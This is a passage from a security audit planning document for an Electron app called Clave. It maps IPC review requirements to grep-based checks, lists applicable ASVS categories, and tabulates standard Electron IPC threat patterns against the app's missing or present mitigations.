| Quick run command | `grep -rn 'ipcMain.handle\|ipcMain.on' src/main/` |
| Full suite command | N/A -- manual verification against IPC inventory table |

### Phase Requirements -> Test Map
| Req ID | Behavior | Test Type | Automated Command | File Exists? |
|--------|----------|-----------|-------------------|-------------|
| IPC-01 | All IPC channels enumerated and tiered | manual | Cross-reference preload (104) against handler files | N/A |
| IPC-02 | Sandbox impact documented | manual | Verify `sandbox: false` at src/main/index.ts:36 | N/A |
| IPC-03 | Sender verification assessed | manual | `grep -rn 'event.sender' src/main/ipc-handlers/` confirms no identity checks | N/A |

### Sampling Rate
- **Per task:** Verify each tier assignment against handler source code
- **Phase gate:** All 104 channels accounted for in inventory table; sandbox analysis complete

## Security Domain

### Applicable ASVS Categories

| ASVS Category | Applies | Standard Control |
|---------------|---------|-----------------|
| V2 Authentication | No | N/A for this phase |
| V3 Session Management | No | N/A for this phase |
| V4 Access Control | **Yes** | IPC sender verification (missing); privilege tiering |
| V5 Input Validation | **Yes** | Runtime type validation on IPC inputs (missing) |
| V6 Cryptography | No | N/A for this phase |

### Known Threat Patterns for Electron IPC

| Pattern | STRIDE | Standard Mitigation | Clave Status |
|---------|--------|---------------------|--------------|
| IPC channel hijacking from rogue webContents | Spoofing | Validate `event.sender` against known `webContents.id` | **MISSING** |
| Type confusion via unvalidated IPC args | Tampering | Runtime schema validation (zod/joi) | **MISSING** |
| Over-privileged IPC surface | Elevation of Privilege | Minimize exposed channels; sandbox renderer | **sandbox:false; 104 channels exposed** |
| Prototype pollution via preload | Tampering | contextIsolation | Present (default true) |

## Sources

### Primary (HIGH confidence)
- **Source code inspection:** `src/main/index.ts`, `src/preload/index.ts`, all 17 files in `src/main/ipc-handlers/`, `src/main/pty-manager.ts`, `src/main/ssh-manager.ts`, `src/main/file-manager.ts`, `src/main/openclaw-client.ts`, `src/main/location-manager.ts`, `src/main/notification-manager.ts`
- [Electron Security Tutorial](https://www.electronjs.org/docs/latest/tutorial/security) -- sandbox behavior, IPC sender validation recommendations
- [Electron Process Sandboxing](https://www.electronjs.org/docs/latest/tutorial/sandbox) -- sandbox:true vs sandbox:false preload behavior

### Secondary (MEDIUM confidence)
- [Electron Breach to Barrier Blog Post](https://www.electronjs.org/blog/breach-to-barrier) -- sandbox migration guidance
- Project research documents: `.planning/research/ARCHITECTURE.md`, `.planning/research/PITFALLS.md`

## Metadata

**Confidence breakdown:**
- IPC enumeration: HIGH -- all channels verified via source code inspection of preload and handler files
- Sandbox analysis: HIGH -- explicit `sandbox: false` confirmed; Electron defaults verified via official docs
- Tier classification: HIGH -- each handler traced to its privileged operation with code references
- Sender verification: HIGH -- comprehensive grep confirms zero identity checks

**Research date:** 2026-05-02
**Valid until:** Stable -- findings based on source code analysis, valid until codebase changes
